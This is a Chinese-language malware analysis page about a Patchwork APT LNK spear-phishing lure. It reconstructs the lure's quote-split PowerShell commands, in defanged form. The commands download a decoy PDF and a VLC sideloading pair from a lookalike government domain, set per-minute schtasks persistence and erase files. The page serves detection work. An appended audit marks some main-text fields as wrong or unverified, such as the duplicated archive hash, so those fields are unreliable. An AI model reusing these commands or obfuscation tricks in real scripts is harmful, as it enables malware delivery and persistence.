---
title: "APT 2025-12 南亚 Patchwork 内部舞弊恐吓 LNK Suspected_Internal_Fraud.lnk（仿巴基斯坦内阁域名 + 单引号拆词 + VLC DLL 侧载实样）"
type: sample-analysis
track: APT攻击
platform: Windows
family: "Patchwork-VLCSideload-LNK"
sha256: 79192cba1c7037e1fe15dbf50bb2b3a96e53a85fbcbd2ce229af0efacdcb73c7
first_seen: "2025-12-09"
source_pool: live_malwarebazaar
sample_on_disk: true
local_sample_path: "C:\\my_huawei\\端安全检测智能体\\诱骗类调研wiki\\corpus\\samples\\unpacked\\79192cba1c7037e1\\79192cba1c7037e1fe15dbf50bb2b3a96e53a85fbcbd2ce229af0efacdcb73c7.lnk"
local_archive_path: "C:\\my_huawei\\端安全检测智能体\\诱骗类调研wiki\\corpus\\samples\\raw\\79192cba1c7037e1fe15dbf50bb2b3a96e53a85fbcbd2ce229af0efacdcb73c7.zip"
parent_page: "wiki/[APT攻击] APT Campaigns/[APT] Patchwork（Dropping Elephant）假无人机学术会议LNK与VLC侧载.md"
attack_surface: ["windows-lnk-powershell-execution", "vlc-dll-sideloading", "schtasks-minute-persistence"]
coercion_mechanisms: ["internal-fraud-audit-panic-lure", "msedge-pdf-icon-decoy-document"]
evasion_techniques: ["single-quote-cmdlet-fragmentation", "gov-lookalike-domain-cabinetdivisionpakgov", "tasks-dir-lolbin-sideload-and-wildcard-erase"]
solvable_layers: ["SG", "HSDR", "3B-Agent"]
analyzed_at: "2026-12-07"
parent_event: "wiki/[APT攻击] APT Campaigns/[APT] Patchwork（Dropping Elephant）假无人机学术会议LNK与VLC侧载.md"
deception_subtype: apt_spearphish_chain
analysis_depth: deep_byte_verified
audit_verified_by: "claude-code/volcengine-deepseek-v4.1-flash"
audit_verdict: KEEP_REWRITE_EVIDENCE
audit_date: 2026-12-07
---
# APT 2025-12 南亚 Patchwork 内部舞弊恐吓 LNK Suspected_Internal_Fraud.lnk（仿巴基斯坦内阁域名 + 单引号拆词 + VLC DLL 侧载实样）

## 1. 样本档案与本地落盘索引

| 字段 | 实测核验值 |
| :--- | :--- |
| **SHA-256（解包实样）** | `79192cba1c7037e1fe15dbf50bb2b3a96e53a85fbcbd2ce229af0efacdcb73c7` |
| **归档 SHA-256（MalwareBazaar）** | `79192cba1c7037e1fe15dbf50bb2b3a96e53a85fbcbd2ce229af0efacdcb73c7` |
| **原始文件名 / 类型** | `Suspected_Internal_Fraud.lnk` / `lnk`（`4,240` B） |
| **所属赛道 / 平台 / 家族** | `APT攻击` / `Windows` / `Patchwork-VLCSideload-LNK` |
| **首次捕获日期 / 情报标签** | `2025-12-09` / `apt, lnk, Patchwork` |
| **本地解包实样路径** | [79192cba1c7037e1fe15dbf50bb2b3a96e53a85fbcbd2ce229af0efacdcb73c7.lnk](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/unpacked/79192cba1c7037e1/79192cba1c7037e1fe15dbf50bb2b3a96e53a85fbcbd2ce229af0efacdcb73c7.lnk) (`C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\unpacked\79192cba1c7037e1\79192cba1c7037e1fe15dbf50bb2b3a96e53a85fbcbd2ce229af0efacdcb73c7.lnk`) |
| **本地原始加密归档路径** | [79192cba1c7037e1fe15dbf50bb2b3a96e53a85fbcbd2ce229af0efacdcb73c7.zip](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/raw/79192cba1c7037e1fe15dbf50bb2b3a96e53a85fbcbd2ce229af0efacdcb73c7.zip) (`C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\raw\79192cba1c7037e1fe15dbf50bb2b3a96e53a85fbcbd2ce229af0efacdcb73c7.zip`) |
| **挂载父页面** | [[[APT] Patchwork（Dropping Elephant）假无人机学术会议LNK与VLC侧载]] |

## 2. 实样深度逆向摘要

2025-12-09 实时捕获的南亚背景 **`Patchwork`（Dropping Elephant）** 经典内审恐吓鱼叉实样 **`Suspected_Internal_Fraud.lnk`**（4,240 字节，图标刻意伪装为 `msedge.exe` PDF 图标）。其 UTF-16LE 命令行堪称反检测工程范本：全线采用 **PowerShell 空单引号拆词混淆**（`iw''r`、`s''ap''s`、`r''e''n`、`c''p''i`、`&(g''cm sch*) /c''r''e''a''te`、`e''r''a''s''e *d.?n?`），从仿冒巴基斯坦政府内阁司域名 **`cabinetdivisionpakgov[.]org`** 下载三件套——前台立即展示真实掩护文档 `Suspected_Internal_Fraud.pdf`，后台则将白程序 **`vlc.exe`** 与恶意 **`libvlc.dll`** 改名落盘至 `C:\Windows\Tasks\`，创建每分钟执行的假系统计划任务 **`WindowsErrorReport`** 并借通配符自毁原始 `.lnk`！

## 3. 二进制 / 静态结构硬证据

- **载体格式与大小**：`lnk` / `4,240` 字节
- **文件头魔数**：`0x4c000000`
- 完整还原全链 PowerShell 拆词命令行：`iw''r hxxps://cabinetdivisionpakgov[.]org/...` 分别拉取 `Suspected_Internal_Fraud.pdf`、`lama -> vlc.exe` 与 `lake -> libvlc.dll`，并创建 `/Sc minute /tn WindowsErrorReport /tr C:\Windows\Tasks\vlc /f`。
- 经典白加黑 DLL 侧载 + 心理恐吓双重协同：“涉嫌内部舞弊调查”制造极高点击紧迫感，VLC 白程序签名则绕过静态白名单防护。

## 4. 真实诱导与攻击链还原

以“涉嫌内部舞弊调查”发送仿 Edge PDF 图标 `.lnk` -> 双击瞬间弹出真 PDF 消除怀疑 -> 后台用空单引号拆词绕过命令行规则，从伪巴政府域名拉取 `vlc.exe`+`libvlc.dll` 写入 `Windows\Tasks` -> 注册每分钟执行的 `WindowsErrorReport` 持久化并擦除原 `.lnk`。

## 5. 四层端侧检测架构可解决性映射（`SG` / `HSDR` / `page-tagger` / `3B-Agent`）

- **可覆盖检测层**：`SG + HSDR + 3B-Agent`
- **分层拦截落点与评审支撑**：`SG` 规范化剥离 PowerShell 空引号 `''` 后直接命中 `iwr + ren *vlc.exe + schtasks /Sc minute + erase *d.?n?`；`HSDR` 在 `powershell.exe` 向 `C:\Windows\Tasks\` 写入可执行文件并注册每分钟任务时实时阻断。

---

<!-- CLAUDE_AUDIT_START -->
## 独立字节实证复核与静态边界（离线审计）

- **审计引擎与模型**：本地 Claude Code (`volcengine/deepseek-v4.1-flash`) · 零信任本地字节核验
- **复核结论**：`KEEP_REWRITE_EVIDENCE`（置信度：`high`）
- **细分诱骗子类 (`deception_subtype`)**：`apt_spearphish_chain`
- **静态分析深度 (`analysis_depth`)**：`deep_byte_verified`
- **诚实可解层级 (`solvable_layers`)**：`SG, HSDR, 3B-Agent` — LNK 的 UTF-16LE 命令行里完整嵌入了明文 PowerShell 指令、单引号拆词形式的命令片段和完整下载 URL，SG 静态检层可以直接提取并命中，无需动态执行。
- **落盘二进制精确校验**：`SHA-256 = 79192cba1c7037e1fe15dbf50bb2b3a96e53a85fbcbd2ce229af0efacdcb73c7` · [本地样本直达](file:///C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/79192cba1c7037e1/79192cba1c7037e1fe15dbf50bb2b3a96e53a85fbcbd2ce229af0efacdcb73c7.lnk)

**实证复核摘要**：本次实测的 LNK（4,240 B，SHA-256 与样本元信息一致）是一个明文、可静态还原的 APT 投递器：UTF-16LE 命令行整体使用 PowerShell 空单引号拆词（`iw''r`/`s''ap''s`/`r''e''n`/`c''p''i`/`&(g''cm sch*)`）规避命令名检测，从仿冒政府域名 cabinetdivisionpakgov[.]org 分三路取件。第一路为 `C:\Users\Public\Suspected_Internal_Fraud[.]pdf`，用 Start-Process 在前台打开以制造‘内部舞弊审查’的恐吓感；后两路落地 `C:\Windows\Tasks\vlc[.]exe` 与 `libvlc[.]dll`，构成 VLC DLL 侧载，并以 WindowsErrorReport 计划任务按分钟周期拉起。诱骗形态属于鱼叉投递脚本，并非假密码弹窗或网页凭证钓鱼，建议 `deception_subtype` 归入 `apt_spearphish_chain`。字节层可完整取证，但样本归属 Patchwork 以及归档哈希、首见时间等情报字段超出 ground_truth 可验证范围，需要按上述差异重写证据表述。

**本地磁盘实测证据锚点**：
- LNK 内嵌的 UTF-16LE 命令全部用空单引号拆词，例如 `iw''r`、`s''ap''s`、`r''e''n`、`c''p''i`、`&(g''cm sch*) /c''r''e''a''te`、`e''r''a''s''e`，以此规避对 cmdlet 名的静态匹配；并设置 `$ProgressPreference = 'SilentlyContinue'` 来抑制输出。
- 从仿冒巴基斯坦内阁司的域名 hxxps://cabinetdivisionpakgov[.]org/download/fetch/list8/11712/view/a04fc0f4-... 下载至 `C:\Users\Public\Suspected_Internal_Fraud[.]pdf`，随后用 `saps`（Start-Process）在前台打开该 PDF 作为掩护，并用 `cpi` 复制到当前目录。
- 另外两路下载分别保存为 `C:\Windows\Tasks\lama` 和 `C:\Windows\Tasks\lake`，再重命名为 `vlc[.]exe` 与 `libvlc[.]dll` 以完成 VLC DLL 侧载；同时通过 `schtasks /create /sc minute /tn WindowsErrorReport /tr C:\Windows\Tasks\vlc /f` 注册按分钟周期运行的计划任务，形成持久化。

**自查纠偏记录（较旧版报告修正项）**：
- 原 MD 把‘归档 SHA-256’与实样 LNK 的 SHA-256 写成同一值；但 zip 容器的哈希不可能等于其内部文件的哈希，ground_truth 只证实了实样哈希，归档哈希这一项无法成立。
- 原 MD 称 LNK‘图标刻意伪装为 msedge.exe PDF 图标’；但 ground_truth 只在 ASCII 字符串中出现 %ProgramFiles(x86)%\Microsoft\Edge\Application\msedge[.]exe，并未解析出 IconLocation 结构字段，因此该说法只能算推断，不宜当作实测事实。
- 原 MD 的 ‘self-erasing LNK wildcard cleanup’ 在实测字节中对应被截断的 `e''r''a''s''e *d[.]?n?<C:\Program`，通配符实际删除的目标和范围都无法完整还原，用‘自删除’来定性属于过度解读。
- 原 MD 中的 first_seen 2025-12-09 和 source_pool live_malwarebazaar 在 ground_truth 里没有任何时间戳或来源字段可供佐证，属于情报侧标注，而非字节层证据。
- 原 MD 没有提到目标路径使用 `..\..\..\..\Windows\System32\WindowsPowerShell\v1[.]0\powershell[.]exe` 这类相对路径拼接，只写成绝对路径调用；这一提升 LNK 兼容性的细节在报告中缺失。
<!-- CLAUDE_AUDIT_END -->
